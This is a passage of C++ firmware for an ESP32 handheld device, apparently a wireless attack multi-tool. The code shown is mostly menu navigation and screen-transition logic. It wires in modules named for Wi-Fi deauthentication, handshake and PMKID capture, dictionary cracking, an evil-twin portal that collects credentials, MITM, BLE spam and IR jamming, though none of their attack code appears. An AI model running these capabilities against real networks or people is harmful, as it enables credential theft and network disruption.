      nfcNtagPag += 4;
      if (nfcNtagPag < nfcNtagPaginas) { nfcSub = G_VERIFY; if (atual == NFC_GRAVA) redesenha(CORPO); break; }
      { char d[140];
        const char *tit = nfcNtagModo == NTAG_URL ? "URL" : nfcNtagModo == NTAG_TEXTO ? "Texto" : "Contato";
        const char *st = nfcNtagModo == NTAG_URL ? "gravada" : "gravado";
        const char *art = nfcNtagModo == NTAG_URL ? "a" : "o";
        snprintf(d, sizeof d, "%s NDEF %s e conferid%s (%u bytes, %u páginas).", tit, st, art, (unsigned)nfcNtagLen, (unsigned)nfcNtagPaginas);
        nfcResultaPara = NFC_CRIAR; nfcResultado(true, false, "NTAG gravado", d); }
      break;
    }
    default: break;
  }
}
static void nfcTrata(uint32_t m) {
  if (nfcSub == D_COMPUTE) { darkRecebeCalculo(m); return; }
  if (darkCalculando) { nfcT = m + 20; return; }
  if (nfcOcioso) {
    if ((int32_t)(m - nfcT) < 0) return;
    nfcLanca();
    if (nfcOcioso) return;
  }
  if (nfcAnda(m)) nfcRecebe(m);
}
static void procuraRedes() {
  if (procurando) return;
  if (wifiAtivo) { eventoLog("scan: radio ocupado por outra operacao Wi-Fi"); return; }
  if (apLigado) paraAp();
  if (!wifiPreparaSta()) { falhou = true; return; }
  WiFi.setScanActiveMinTime(30); redesIni = millis();
  falhou = WiFi.scanNetworks(true, false, false, 120) == WIFI_SCAN_FAILED; procurando = !falhou;
  if (falhou) eventoLog("scan: falha ao iniciar"); else eventoLog("scan: busca iniciada");
}
static bool telaNfc(Tela t) { return t == NFC || t == NFC_MODULOS || t == NFC_LER || t == NFC_CRIAR || t == NFC_ATAQUES || t == NFC_ESCANEA || t == NFC_CONFIRMA || t == NFC_ALVO || t == NFC_FIM || t == NFC_EMULA || t == NFC_GRAVA || t == NFC_DADOS || t == NFC_VCARD || t == NFC_UID; }
static bool telaNfcOp(Tela t) { return t == NFC_ESCANEA || t == NFC_ALVO || t == NFC_UID; }
static int grupoTela(Tela t) {
  if (t == INICIO) return 0;
  if (t == REDE_MODULOS) return 1;
  if (t == WIFI_MODULOS) return 2;
  if (t == BT_MODULOS) return 3;
  if (t == NFC_MODULOS) return 4;
  if (t == IR_MODULOS) return 5;
  if (t == PENDRIVE) return 6;
  if (t == AJUSTES) return 7;
  if (t == JOGOS) return 8;
  if (t == WIFI || t == WIFI_DETALHE || t == WIFI_SALVAS || t == WIFI_CONECTA || t == WIFI_TECLADO || t == WIFI_ATAQUES || t == WIFI_ATQ_DISRUPCAO || t == WIFI_ATQ_OBSERVA || t == WIFI_ATQ_CAPTURA || t == WIFI_PMKID || t == WIFI_DICIONARIO) return 2;
  if (t == BT_SCAN || t == BT_DETALHE || t == BT_ATAQUES) return 3;
  if (telaNfc(t)) return 4;
  if (t == IR || t == IR_DETALHE || t == IR_APRENDER || t == IR_JAMMER || t == IR_TVGONE || t == IR_DESCOBRE || t == IR_ATAQUES) return 5;
  if (t == TOQUE || t == CALIBRAR || t == BATERIA || t == OTA_WIFI || t == MONITOR || t == ENERGIA) return 7;
  if (t == JOGO_21 || t == JOGO_MILHAO) return 8;
  return -1;
}
static bool transicaoCurta(Tela de, Tela para) {
  return !navegandoFisico && !navRestaurando && !telaLog(para) && grupoTela(de) != grupoTela(para);
}
static const bool PISCAR = true;                         // pálpebras na troca de tela; false desliga
static void piscaTroca(Tela origem) {                    // fecha sobre o frame atual, abre no novo
  uint32_t t0 = micros();
  if (!PISCAR || !piscaBuf || !transicaoCurta(origem, atual)) {
    desenha(); latPintaTela = micros() - t0;
    uint32_t e0 = micros(); envia(TUDO); latEnvioTela = micros() - e0; latTroca = micros() - t0; return;
  }
  const int N = 6, LIM = 124;                            // metade da tela + folga -> fecha de vez
  latEnvioTela = 0;
  for (int s = 1; s <= N; s++) {                         // fecha (fb ainda tem o frame antigo)
    int h = LIM * s / N;
    bloco(0, 0, LARG, h, TAMPA); bloco(0, ALT - h, LARG, h, TAMPA);
    bloco(0, h - 1, LARG, 1, OLHO); bloco(0, ALT - h, LARG, 1, OLHO);
    uint32_t e0 = micros(); envia(TUDO); uint32_t de = micros() - e0; if (de > latEnvioTela) latEnvioTela = de;
    delay(2);
    cuidaPortal(); cuidaDeauth(); cuidaWifiAtaque(); cuidaMitm(); cuidaBle(); cuidaIr(); cuidaSpamBle();   // não trava o resto
  }
  uint32_t td = micros(); desenha(); latPintaTela = micros() - td; memcpy(piscaBuf, fb, LARG * ALT * 2);   // novo frame guardado
  for (int s = N; s >= 0; s--) {                         // abre revelando o novo do centro p/ fora
    int h = LIM * s / N; memcpy(fb, piscaBuf, LARG * ALT * 2);
    if (h > 0) { bloco(0, 0, LARG, h, TAMPA); bloco(0, ALT - h, LARG, h, TAMPA); bloco(0, h - 1, LARG, 1, OLHO); bloco(0, ALT - h, LARG, 1, OLHO); }
    uint32_t e0 = micros(); envia(TUDO); uint32_t de = micros() - e0; if (de > latEnvioTela) latEnvioTela = de;
    delay(2);
    cuidaPortal(); cuidaDeauth(); cuidaWifiAtaque(); cuidaMitm(); cuidaBle(); cuidaIr(); cuidaSpamBle();
  }
  latTroca = micros() - t0;
}
static bool fluxoServidorWifi(Tela t) {
  if (t == OTA_WIFI || t == MONITOR || t == WIFI_MODULOS || t == WIFI || t == WIFI_DETALHE || t == WIFI_HANDSHAKE || t == WIFI_PMKID) return true;
  return otawifi::modoEstacao;
}
static bool telaRadioExclusiva(Tela t) {
  return t == OTA_WIFI || t == MONITOR || t == EVIL_AP || t == TEMA_AP || t == EVIL_DIRETO ||
         t == SSID_ESCOLHA || t == PAINEL_ESCOLHA || t == WIFI_DEAUTH || t == WIFI_BEACON ||
         t == WIFI_PROBES || t == WIFI_HANDSHAKE || t == WIFI_PMKID || t == CALIBRAR;
}
static bool fluxoAlvosRede(Tela t) {
  return t == WIFI_CONECTA || t == WIFI_TECLADO || t == REDE_LEITURA || t == REDE_ATAQUES || t == REDE_RECON ||
         t == REDE_MITM || t == REDE_MITM_ATIVO || t == REDE_SERVICOS || t == REDE_SERVICOS_LISTA ||
         t == REDE_SERVICOS_DET || t == REDE_ALVO || t == REDE_HTTP || t == REDE_MONITOR || t == REDE_DISRUPTIVOS ||
         t == REDE_CAPTURAS || t == REDE_CAPTURA_LISTA || t == REDE_CAPTURA_DET || t == EVENTOS || t == EVENTO_DET;
}
static bool telaLog(Tela t) { return t == EVENTOS || t == EVENTO_DET; }
static bool telaDetalhe(Tela de, Tela para) {
  return (de == EVENTOS && para == EVENTO_DET) || (de == REDE_CAPTURA_LISTA && para == REDE_CAPTURA_DET) ||
         (de == REDE_SERVICOS_LISTA && (para == REDE_SERVICOS_DET || para == REDE_ALVO)) ||
         (de == REDE_CAPTURAS && para == REDE_CAPTURA_LISTA) ||
         ((de == REDE_SERVICOS || de == REDE_HTTP) && para == REDE_ALVO) ||
         (de == WIFI && para == WIFI_DETALHE) || (de == BT_SCAN && para == BT_DETALHE) ||
         (de == NFC && para == NFC_CONFIRMA) || (de == IR && para == IR_DETALHE) ||
         (de == PENDRIVE && para == PEN_DETALHE) || (de == CREDENCIAIS && para == CRED_DETALHE) ||
         (de == PEN_DETALHE && (para == PEN_TEXTO || para == PEN_IMAGEM || para == PEN_HTML));
}
static void navEmpilha(uint8_t selecionado) {
  if (!navPilha.empilha({(uint8_t)atual, pagina, (uint8_t)foco, eventosFiltro, selecionado})) {
    navPilha.limpa(); navPilha.empilha({(uint8_t)atual, pagina, (uint8_t)foco, eventosFiltro, selecionado});
  }
}
static bool navVolta() {
  nav::Quadro q; if (!navPilha.desempilha(q)) return false;
  pagina = q.pagina; foco = q.foco; eventosFiltro = q.filtro; usouBotao = true;
  navRestaurando = true; vai((Tela)q.tela); navRestaurando = false;
  return true;
}
static void eventosRetorna() {
  pagina = eventosVoltaPagina; foco = eventosVoltaFoco; usouBotao = true;
  navRestaurando = true; vai(eventosVolta); navRestaurando = false;
}
static void vai(Tela t) {
  Tela origem = atual;
  if (telaDetalhe(atual, t)) navEmpilha(atual == EVENTOS ? (uint8_t)eventoIndiceSeq(eventoDetSeq) : 0);
  else if (!navRestaurando && (t == INICIO || t == REDE_MODULOS)) navPilha.limpa();
  if (t != WIFI_DETALHE || atual != WIFI_DETALHE) senhaRedeVisivel = false;
  if (t == ENERGIA) energiaConfirma = false;
  if (atual == WIFI_TECLADO && t != WIFI_TECLADO) tecHex = false;
  nfcApagando = irApagando = credApagando = false;
  if ((atual == PEN_TEXTO || atual == PEN_IMAGEM || atual == PEN_HTML) && t != atual) penLiberaConteudo();
  if (t == BT_DETALHE || (!telaLog(t) && t != BT_SCAN && (bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO))) paraVarreduraBle();
  if ((telaNfcOp(atual) || atual == NFC_EMULA || atual == NFC_GRAVA) && t != atual && !telaLog(t)) { paraNfc(); nfcCancelaOp(); }
  else if (telaNfc(atual) && !telaNfc(t) && !telaLog(t)) paraNfc();
  if (atual == IR_APRENDER && t != IR_APRENDER && !telaLog(t)) paraIr();
  if (t == IR_APRENDER && atual != IR_APRENDER) iniciaIr();
  if (atual == IR_JAMMER && t != IR_JAMMER && !telaLog(t)) { irJammerAtivo = false; irJammerFalha = false; paraIrTx(); }
  if (atual == IR_TVGONE && t != IR_TVGONE && !telaLog(t)) { irTvAtivo = false; irTvFalha = false; paraIrTx(); }
  if (atual == IR_DESCOBRE && t != IR_DESCOBRE && !telaLog(t)) { paraIrDesc(); irDescFalha = false; }
  if (atual == IR_DETALHE && t != IR_DETALHE && !telaLog(t)) paraIrTx();
  if (t == IR) irCarrega();
  if (t == NFC_GRAVA && atual != NFC_GRAVA) nfcPreparaTlvNtag();
  if ((atual == BT_SPAM || atual == BT_SPAM_MARCAS) && t != atual && !telaLog(t)) paraSpamBle();
  if (atual == WIFI_DICIONARIO && t != atual) { dicMostra = false; if (!telaLog(t)) dicPara(); }
  if ((atual == WIFI_DEAUTH || atual == WIFI_BEACON || atual == WIFI_PROBES || atual == WIFI_HANDSHAKE || atual == WIFI_PMKID) && t != atual && !telaLog(t)) paraWifiAtaque();
  if (atual == WIFI && wifiEscolha && t != WIFI && t != WIFI_DEAUTH && t != WIFI_HANDSHAKE && t != WIFI_PMKID) wifiEscolha = 0;
  if (atual == REDE_MITM_ATIVO && t != REDE_MITM_ATIVO && !telaLog(t) && mitmEstado != MITM_PARADO) {
    mitmPosRestaurar = t; mitmPosAtiva = true;
    if (mitmEstado == MITM_RESTAURANDO) return;
    paraMitm(); return;
  }
  if (atual == REDE_RECON && t != REDE_RECON) paraRecon(true);
  if ((atual == REDE_SERVICOS_LISTA || atual == REDE_SERVICOS_DET) && t != REDE_SERVICOS_LISTA && t != REDE_SERVICOS_DET) redeserv::descarta();
  if (atual == REDE_HTTP && t != REDE_HTTP) redehttp::descarta();
  if (atual == REDE_MONITOR && t != REDE_MONITOR) redemon::descarta();
  if ((atual == REDE_CAPTURA_LISTA || atual == REDE_CAPTURA_DET) && t != REDE_CAPTURA_LISTA && t != REDE_CAPTURA_DET) capturas::libera();
  if (atual == REDE_ATAQUES && t == REDE_MODULOS) { redeserv::descarta(); redehttp::descarta(); redemon::descarta(); }
  if ((conEstado != CON_PARADO || conQueda) && telaRadioExclusiva(t)) paraConexao();
  if ((otawifi::ativo() || otawifi::modoEstacao || otawifi::iniciandoEstacao) && t != atual) {
    bool trocaModo = (t == OTA_WIFI && otawifi::modoEstacao) || (t == MONITOR && !otawifi::modoEstacao);
    bool exclusiva = telaRadioExclusiva(t) && t != OTA_WIFI && t != MONITOR && t != WIFI_HANDSHAKE && t != WIFI_PMKID;
    if (otawifi::modoEstacao) {
      if (trocaModo || exclusiva) otawifi::para();
    } else {
      bool mantemServidor = !trocaModo && !exclusiva && fluxoServidorWifi(atual) && fluxoServidorWifi(t);
      if (!mantemServidor) otawifi::para();
    }
  }
  bool lePen = t == PENDRIVE && atual != PEN_DETALHE;      // do detalhe volta para a mesma lista
  if (lePen) { penNivel = 0; penPagina = 0; penEstado = PEN_LENDO; }
  if (fluxoAlvosRede(atual) && !fluxoAlvosRede(t)) { paraRecon(); reconAutoIp[0] = 0; }
  bool abreCaptura = t == REDE_CAPTURA_LISTA && atual != REDE_CAPTURA_LISTA && atual != REDE_CAPTURA_DET;
  atual = t; pagina = navRestaurando ? pagina : t == PENDRIVE ? penPagina : 0; tqx = -1;
  if (abreCaptura) {
    if (mitmResumoPend) { mitmResumoProx = 0; cuidaMitmResumo(); }
    capturas::carrega();
  }
  if (t == NFC || t == NFC_MODULOS || t == NFC_LER || t == NFC_CRIAR || t == NFC_ATAQUES || t == INICIO) nfcOk = temNfc();
  if (t == NFC) nfcCarrega();
  if (t == NFC_ESCANEA) nfcIniciaEscaneamento();
  else if (t == NFC_ALVO) nfcIniciaAlvo();
  if (t == NFC_EMULA) { nfcPreparaUidEmul(); nfcPreparaNdefEmul(); }
  if (t == NFC_DADOS) nfcDadosPag = 0;
  if (t == NFC_VCARD) nfcPreparaTlvNtag();
  if (t == NFC_GRAVA) { nfcNtagPag = 0; nfcPreparaTlvNtag(); }
  if (t == CREDENCIAIS) { credEscolhida = -1; credCarrega(); }
  if (t == IR) { irSel = -1; irApagando = false; }
  if (t == IR_JAMMER || t == IR_TVGONE) { irJammerFalha = false; irTvFalha = false; }
  if (t == JOGO_21) bjAbre();
  if (t == JOGO_MILHAO) milAbre(); else if (mil::T) milFecha();
  if (t == OTA_WIFI) { if (apLigado) paraAp(); paraSpamBle(); if (bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO) paraVarreduraBle(); otawifi::inicia(apCanal); }
  if (t == MONITOR) {
    if (apLigado) paraAp(); paraSpamBle(); if (bleEstado == BLE_VARRANDO || bleEstado == BLE_INICIANDO) paraVarreduraBle();
    char ss[33] = "", pw[65] = "", ch[33] = "";
    { Preferences pf; pf.begin("monitor", true); pf.getString("ssid", ss, sizeof ss); pf.getString("senha", pw, sizeof pw); pf.getString("chave", ch, sizeof ch); pf.end(); }
    bool mudou = false;
    if (!ss[0] && conSsid[0]) { snprintf(ss, sizeof ss, "%s", conSsid); snprintf(pw, sizeof pw, "%s", conSenha); mudou = true; }
    if (!ch[0]) { wifiretry::chaveLocal(ch, sizeof ch, esp_random(), esp_random()); mudou = true; }
    if (ss[0]) {
      if (mudou) { Preferences pf; pf.begin("monitor", false); pf.putString("ssid", ss); pf.putString("senha", pw); pf.putString("chave", ch); pf.end(); }
      eventoLog("Monitor: provisionando %s", ss); otawifi::iniciaEstacao(ss, pw, ch);
    } else {
      otawifi::estado = otawifi::FALHOU; snprintf(otawifi::erro, sizeof otawifi::erro, "sem rede provisionada");
    }
  }
  if (t == WIFI_SALVAS) { credCarrega(); if (!demo) procuraRedes(); }
  if (t == WIFI) { if (apLigado) paraAp(); credCarrega(); if (!demo) procuraRedes(); }   // re-varre ao voltar (chaves novas aparecem)
  if (t == BT_SCAN && btNovo) { btNovo = false; if (apLigado) paraAp(); procurando = false; bleEstado = BLE_INICIANDO; }
  piscaTroca(origem);
  if (lePen) { penCarrega(); redesenha(TUDO); }
}
static void penRecarrega() { penEstado = PEN_LENDO; redesenha(TUDO); penCarrega(); pagina = min(pagina, paginasPen() - 1); redesenha(TUDO); }
static void penEscolhe(int i) {                       // pasta entra, arquivo mostra os detalhes
  if (penEstado != PEN_PRONTO || i < 0 || i >= penN) return;
  if (!penItens[i].pasta) { penSel = i; penPagina = pagina; vai(PEN_DETALHE); return; }
  if (penNivel == PEN_NIVEIS) return;
  penPagNivel[penNivel] = pagina; penPilha[penNivel++] = penItens[i]; pagina = 0; penRecarrega();
}
static void cuidaPendrive() {                         // espetou ou tirou: atualiza sozinho
  static uint32_t ult = 0; static uint8_t sumiu = 0; if ((atual != INICIO && atual != PENDRIVE && atual != JOGO_MILHAO && atual != JOGOS) || millis() - ult < 1000) return;
  uint8_t antes = penLinhas; penLinhas = penLe19e20(); ult = millis();
  if (atual == JOGO_MILHAO) { sumiu = penLinhas == 1 || !mil::T ? 0 : sumiu + 1; if (sumiu > 1) { sumiu = 0; vai(JOGOS); } return; }   // tirou o pendrive (2 leituras): o jogo some
  sumiu = 0;
  if (atual == INICIO || atual == JOGOS) { if (penLinhas != penVista) redesenha(atual == INICIO ? Ret{0, 106, 140, 76} : JOGOS_AREA); return; }
  if (penLinhas == antes) return;
  if (penLinhas == 1) penRecarrega();
  else { penEstado = PEN_ERRO; penErro = "nenhum pendrive"; penN = 0; penNivel = 0; pagina = 0; redesenha(TUDO); }
}
static void bjMostra() {                               // redesenha depois de uma jogada; o foco volta ao 1o botao quando a fase muda
  static bj::Fase antes = bj::APOSTA; bjPasso = millis();
  if (bjJogo.fase != antes) { antes = bjJogo.fase; foco = 0; if (antes == bj::APOSTA) bjSalva(); }
  redesenha(TUDO);
}
static void bjToca(int id) {
  switch (id) {
    case B_BJ_CARTAS: bj::comeca(bjJogo); break;
    case B_BJ_MENOS: bj::mudaAposta(bjJogo, -1); break;
    case B_BJ_MAIS: bj::mudaAposta(bjJogo, 1); break;
    case B_BJ_PEDE: bj::pede(bjJogo); break;
    case B_BJ_PARA: bj::para(bjJogo); break;
    case B_BJ_DOBRA: bj::dobra(bjJogo); break;
  }
  bjMostra();
  if (id == B_BJ_MENOS || id == B_BJ_MAIS) {             // "-" e "+" somem no limite: mantem o foco no mesmo botao, nunca no "voltar"
    int f = 0; for (int i = 0; i < (int)botoes.size(); i++) if (botoes[i].id == id) f = i;
    if (usouBotao && f != foco) { foco = f; redesenha(TUDO); }
  }
}
static void milToca(int id) {
  if (!mil::T) { if (id == B_VOLTA) vai(JOGOS); else { milAbre(); redesenha(TUDO); } return; }
  mil::Pede p = mil::toca(id); if (p == mil::SAI) { vai(JOGOS); return; }
  if (p == mil::SALVA) { mil::T->salvando = true; redesenha(TUDO); milGrava(); mil::T->salvando = false; }
  redesenha(TUDO);
}
static void executa(int id) {
  if (atual == JOGO_MILHAO) { milToca(id); return; }
  if (atual == JOGO_21 && id >= B_BJ_CARTAS) { bjToca(id); return; }
  if (atual == JOGOS && id >= B_JOGO_21) { if (id == B_JOGO_21) vai(JOGO_21); else if (penLinhas == 1) vai(JOGO_MILHAO); return; }
  if (atual == WIFI_TECLADO && id >= B_TECLA && id < B_TECLA + 40) {
    int k = id - B_TECLA; tecAdiciona(TECLADOS[tecModo][k / 10][k % 10]); redesenha(TUDO); return;
  }
  if (atual == INICIO && id < 9) { static const Tela T[] = {WIFI_MODULOS, REDE_ATAQUES, BT_MODULOS, NFC_MODULOS, IR_MODULOS, EVENTOS, PENDRIVE, AJUSTES, JOGOS}; if (id == 1) leituraVolta = INICIO; vai(T[id]); return; }
  if (id >= B_SERVICO_ITEM && id < B_SERVICO_ITEM + 3) {
    uint8_t sel = pagina * 3 + id - B_SERVICO_ITEM;
    if (atual == REDE_SERVICOS_LISTA && redeserv::d && sel < redeserv::n) { redeserv::detalheSel = sel; vai(REDE_SERVICOS_DET); }
    return;
  }
  if (id >= B_ALVO_ITEM && id < B_ALVO_ITEM + 3) {
    int host; uint8_t ip[4]; uint16_t porta;
    if (atual == REDE_ALVO && redeserv::alvoPorOrdem(pagina * 3 + id - B_ALVO_ITEM, host, ip, porta)) {
      memcpy(redeserv::alvo, ip, 4); redeserv::alvoPronto = 1; redeserv::alvoPorta = porta;
      redeserv::op.estado = redeop::PARADO; redeserv::op.erro = nullptr;
      vai(redeserv::finalidade == redeserv::ALVO_HTTP ? REDE_HTTP : REDE_SERVICOS_LISTA);
    }
    return;
  }
  if (id >= B_CAPTURA_ITEM && id < B_CAPTURA_ITEM + 6) {
    if (atual == REDE_CAPTURAS) { capturas::tipo = (captura::Tipo)(id - B_CAPTURA_ITEM); vai(REDE_CAPTURA_LISTA); }
    return;
  }
  if (id >= B_CAPTURA_REGISTRO && id < B_CAPTURA_REGISTRO + 3) {
    if (atual == REDE_CAPTURA_LISTA && capturas::d) {
      int sel = (int)capturas::n - 1 - (pagina * 3 + id - B_CAPTURA_REGISTRO);
      if (sel >= 0 && sel < (int)capturas::n) { capturas::selecionado = sel; vai(REDE_CAPTURA_DET); }
    }
    return;
  }
  if (id >= B_SALVA_ITEM && id < B_SALVA_ITEM + CRED_POR_PAG) {
    int idx = credIndicePorOrdem(pagina * CRED_POR_PAG + id - B_SALVA_ITEM);
    if (atual == WIFI_SALVAS && idx >= 0) {
      const Credencial &c = credRing[idx];
      if (!redeConectada(c.ssid)) {
        snprintf(conSsid, sizeof conSsid, "%s", c.ssid); snprintf(conSenha, sizeof conSenha, "%s", c.senha);
        conexaoVolta = WIFI_SALVAS; iniciaConexao();
      }
      vai(WIFI_CONECTA);
    }
    return;
  }
  if (id >= B_EVENTO_ITEM && id < B_EVENTO_ITEM + 3) {
    if (atual == EVENTOS) { const eventos::Item *e = eventoPosicao(pagina * 3 + id - B_EVENTO_ITEM); if (e) { eventoDetSeq = e->seq; vai(EVENTO_DET); } }
    return;
  }
  if (id >= B_IR_ITEM && id < B_SERVICOS_ABRE) { int idx = pagina * irPorPag + id - B_IR_ITEM; if (idx >= 0 && idx < (int)irQtd) { irSel = idx; vai(IR_DETALHE); } return; }
  if (id >= B_PEN_ITEM && id < B_IR_ITEM) { penEscolhe(pagina * POR_PAG + id - B_PEN_ITEM); return; }
  if (id >= B_NFC_ITEM && id < B_PEN_ITEM) { int idx = nfcIndicePorOrdem(pagina * NFC_POR_PAG + id - B_NFC_ITEM); if (idx >= 0) { nfcSel = idx; vai(NFC_CONFIRMA); } return; }
  if (id >= B_BT_ITEM && id < B_NFC_ITEM) { int alvo = pagina * POR_PAG + id - B_BT_ITEM; if (alvo >= 0 && alvo < (int)bleQtd) { btEscolhido = alvo; vai(BT_DETALHE); } return; }
  if (id >= B_CRED_ITEM && id < B_BT_ITEM) { int idx = credIndicePorOrdem(pagina * CRED_POR_PAG + id - B_CRED_ITEM); if (idx >= 0) { credEscolhida = idx; vai(CRED_DETALHE); } return; }
  if (id >= B_PAINEL_ITEM && id < B_CRED_ITEM) { int slot = id - B_PAINEL_ITEM; if (slot < PAINEIS_TOTAL) { painelSocial = painelDoMenu((uint8_t)slot); vai(origemPainel); } return; }
  if (id >= B_SSID_ITEM && id < B_PAINEL_ITEM) { int s = pagina * SSID_POR_PAG + id - B_SSID_ITEM; if (s >= 0 && s < SSIDS_FIXOS_N) { ssidFixo = s; vai(EVIL_DIRETO); } return; }
  if (id >= B_TEMA_ITEM && id < B_SSID_ITEM) { int idx = pagina * TEMA_POR_PAG + id - B_TEMA_ITEM; if (idx < PORTAL_TEMAS_N) { portalTema = idx; portalTemaAuto = false; if (portalRodando) portalTemaSujo = true; vai(EVIL_AP); } return; }
  if (id >= B_REDE && id < B_TEMA_ITEM) {
    int alvo = pagina * POR_PAG + id - B_REDE;
    if (alvo < redesVisiveis()) {
      if (atual == WIFI && wifiEscolha) {
        const Rede &r = *redeVisivel(alvo);
        memcpy(wifiAlvoBssid, r.bssid, 6); wifiAlvoCanal = r.canal; snprintf(wifiAlvoSsid, sizeof wifiAlvoSsid, "%s", r.nome.c_str());
        wifiAlvoSinal = r.sinal; wifiAlvoWps = r.wps; wifiAlvoSeg = r.seg; wifiAlvoOk = true;
        if (wifiEscolha == 2) { hsEscolhaModo = false; wifiAtaqueVolta = WIFI_ATQ_CAPTURA; wifiEscolha = 0; vai(WIFI_HANDSHAKE); return; }
        if (wifiEscolha == 3) { wifiAtaqueVolta = WIFI_ATQ_CAPTURA; wifiEscolha = 0; hsConcluido = false; wifiErro = 0; vai(WIFI_PMKID); return; }
        wifiEscolha = 0; vai(WIFI_DEAUTH); return;
      }
      redeEscolhida = alvo; vai(WIFI_DETALHE);
    }
    return;
  }
  switch (id) {
    case B_VOLTA: {
      if (atual == NFC_ALVO && nfcModo == NM_GRAVANDO) break;   // nao interrompe gravacao no meio
      if (atual == NFC_UID && nfcModo == NM_UID) break;         // idem para o UID manual
      if (atual == WIFI && wifiEscolha) { uint8_t modo = wifiEscolha; wifiEscolha = 0; vai(modo == 2 ? WIFI_HANDSHAKE : modo == 3 ? WIFI_ATQ_CAPTURA : WIFI_ATQ_DISRUPCAO); break; }
      if (atual == PENDRIVE && penNivel) { pagina = penPagNivel[--penNivel]; penRecarrega(); break; }
      if (atual == REDE_MITM && mitmConfirma) { mitmConfirma = false; mitmEtapa = 1; redesenha(TUDO); break; }
      if (atual == REDE_MITM && mitmEtapa == 1) { mitmEtapa = 0; redesenha(TUDO); break; }
      if (atual == REDE_MITM && mitmEtapa == 2) { mitmEtapa = 1; redesenha(TUDO); break; }
      if (atual == CALIBRAR && calVolta()) break;
      if (atual == EVENTOS) { eventosRetorna(); break; }
      if (navVolta()) break;
      Tela destino = INICIO;
      switch (atual) {
        case OTA_WIFI: case MONITOR: case BATERIA: case ENERGIA: destino = AJUSTES; break;
        case JOGO_21: destino = JOGOS; break;
        case PEN_DETALHE: destino = PENDRIVE; break;
        case PEN_TEXTO: case PEN_IMAGEM: case PEN_HTML: destino = PEN_DETALHE; break;
        case WIFI_DETALHE: destino = WIFI; break;
        case WIFI_SALVAS: destino = WIFI_MODULOS; break;
        case TEMA_AP: destino = EVIL_AP; break;
        case SSID_ESCOLHA: destino = EVIL_DIRETO; break;
        case PAINEL_ESCOLHA: destino = origemPainel; break;
        case CRED_DETALHE: destino = CREDENCIAIS; break;
        case BT_DETALHE: destino = BT_SCAN; break;
        case BT_SCAN: destino = BT_MODULOS; break;
        case BT_SPAM: case BT_SPAM_MARCAS: destino = BT_ATAQUES; break;
        case IR_DETALHE: destino = IR; break;
        case IR: case IR_APRENDER: destino = IR_MODULOS; break;
        case IR_ATAQUES: destino = IR_MODULOS; break;
        case IR_JAMMER: case IR_TVGONE: case IR_DESCOBRE: destino = IR_ATAQUES; break;
        case CREDENCIAIS: destino = EVIL_AP; break;             // Credenciais agora mora dentro do Evil Twin
        case NFC: destino = NFC_MODULOS; break;
        case NFC_ESCANEA: destino = nfcVoltaLeitura(); break;
        case NFC_FIM: destino = nfcResultaPara; break;
        case NFC_EMULA: case NFC_GRAVA: destino = NFC_CRIAR; break;
        case NFC_CONFIRMA: case NFC_ALVO: destino = NFC; break;
        case NFC_UID: destino = NFC_ATAQUES; break;
        case NFC_LER: case NFC_CRIAR: case NFC_ATAQUES: destino = NFC_MODULOS; break;
        case NFC_DADOS: destino = NFC_CONFIRMA; break;
        case NFC_VCARD: destino = NFC_GRAVA; break;
        case WIFI_MODULOS: destino = otawifi::ativo() ? otawifi::modoEstacao ? MONITOR : OTA_WIFI : REDE_MODULOS; break;
        case BT_MODULOS: destino = REDE_MODULOS; break;
        case BT_ATAQUES: destino = BT_MODULOS; break;
        case WIFI_ATAQUES: destino = WIFI_MODULOS; break;
        case WIFI_ATQ_DISRUPCAO: case WIFI_ATQ_OBSERVA: case WIFI_ATQ_CAPTURA: destino = WIFI_ATAQUES; break;
        case WIFI_PMKID: case WIFI_DICIONARIO: destino = WIFI_ATQ_CAPTURA; break;
        case WIFI_DEAUTH: case WIFI_HANDSHAKE: destino = wifiAtaqueVolta; break;
        case WIFI_BEACON: destino = WIFI_ATQ_DISRUPCAO; break;
        case WIFI_PROBES: destino = WIFI_ATQ_OBSERVA; break;
        case WIFI_CONECTA: destino = conexaoVolta; break;
        case REDE_MITM: case REDE_MITM_ATIVO: case REDE_RECON: destino = redeLeituraVolta; break;
        case REDE_LEITURA: destino = leituraVolta; break;
        case REDE_ATAQUES: destino = leituraVolta; break;
        case REDE_SERVICOS: destino = REDE_ATAQUES; break;
        case REDE_SERVICOS_LISTA: destino = REDE_SERVICOS; break;
        case REDE_SERVICOS_DET: destino = REDE_SERVICOS_LISTA; break;
        case REDE_ALVO: destino = redeserv::alvoVolta; break;
        case REDE_HTTP: destino = REDE_ATAQUES; break;
        case REDE_MONITOR: destino = REDE_ATAQUES; break;
        case REDE_DISRUPTIVOS: destino = REDE_ATAQUES; break;
        case REDE_CAPTURAS: destino = capturas::volta; break;
        case REDE_CAPTURA_LISTA: destino = REDE_CAPTURAS; break;
        case REDE_CAPTURA_DET: destino = REDE_CAPTURA_LISTA; break;
        case EVENTO_DET: destino = EVENTOS; break;
        case TOQUE: case CALIBRAR: destino = AJUSTES; break;
        case WIFI_TECLADO:
          if (renomearHash) { nomeSet(renomearHash, renomearBuf); renomearHash = 0; }
          if (tecVolta == NFC_GRAVA || tecVolta == NFC_VCARD) nfcPreparaTlvNtag();
          destino = tecVolta; break;
        case WIFI: case EVIL_AP: case EVIL_DIRETO: destino = WIFI_MODULOS; break;
        default: destino = INICIO;
      }
      vai(destino); break;
    }
    case B_OTA_PARA: vai(AJUSTES); break;
    case B_ATUALIZA:
      if (atual == CRED_DETALHE && credEscolhida >= 0 && credEscolhida < CRED_MAX && !credRing[credEscolhida].salva) credRing[credEscolhida].salva = credPersiste(credRing[credEscolhida]);
      else if (atual == NFC) { nfcOk = temNfc(); }
      else if (atual == BT_SCAN) reiniciaBle();
      else if (atual == PENDRIVE) { penRecarrega(); break; }
      else if (atual != CRED_DETALHE) procuraRedes();
      redesenha(TUDO); break;
    case B_MAIS:
      if (atual == EVENTO_DET) {
        int pos = eventoIndiceSeq(eventoDetSeq) + 1; const eventos::Item *e = eventoPosicao(pos);
        if (e) {
          eventoDetSeq = e->seq;
          if (navPilha.n) { nav::Quadro &q = navPilha.itens[navPilha.n - 1]; q.selecionado = pos; q.pagina = pos / 3; q.foco = 2 + pos % 3; }
          redesenha(TUDO);
        }
        break;
      }
      if (atual == NFC_DADOS) {
        if (nfcSel >= 0 && nfcSel < NFC_MAX_GUARDADOS) {
          const NfcGuardado &g = nfcGuardados[nfcSel];
          size_t bytes = g.dump ? (g.paginas ? (size_t)g.paginas * 4 : (size_t)g.blocos * 16) : 0;
